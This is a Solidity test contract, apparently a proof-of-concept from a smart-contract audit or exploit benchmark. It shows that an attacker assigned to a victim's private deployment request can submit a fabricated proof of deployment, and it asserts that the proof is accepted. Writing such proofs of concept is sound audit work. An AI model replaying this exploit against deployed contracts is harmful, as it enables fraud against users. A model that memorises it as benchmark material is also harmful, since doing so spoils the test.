// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_306_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("private-deployment-project");
        bytes32 requestID = _createPrivateRequest(victim, attacker, pid);

        vm.prank(attacker);
        blueprint.submitProofOfDeployment(pid, requestID, "fabricated-proof-no-deployment");

        assertEq(
            blueprint.getDeploymentProof(requestID),
            "fabricated-proof-no-deployment",
            "fabricated proof was not accepted"
        );
    }

    function _createPrivateRequest(address victim, address attacker, bytes32 pid)
        private
        returns (bytes32 requestID)
    {
        vm.prank(victim);
        requestID = blueprint.createProjectIDAndPrivateDeploymentRequest(
            pid,
            "base64Proposal",
            attacker,
            "https://server.example"
        );
    }
}
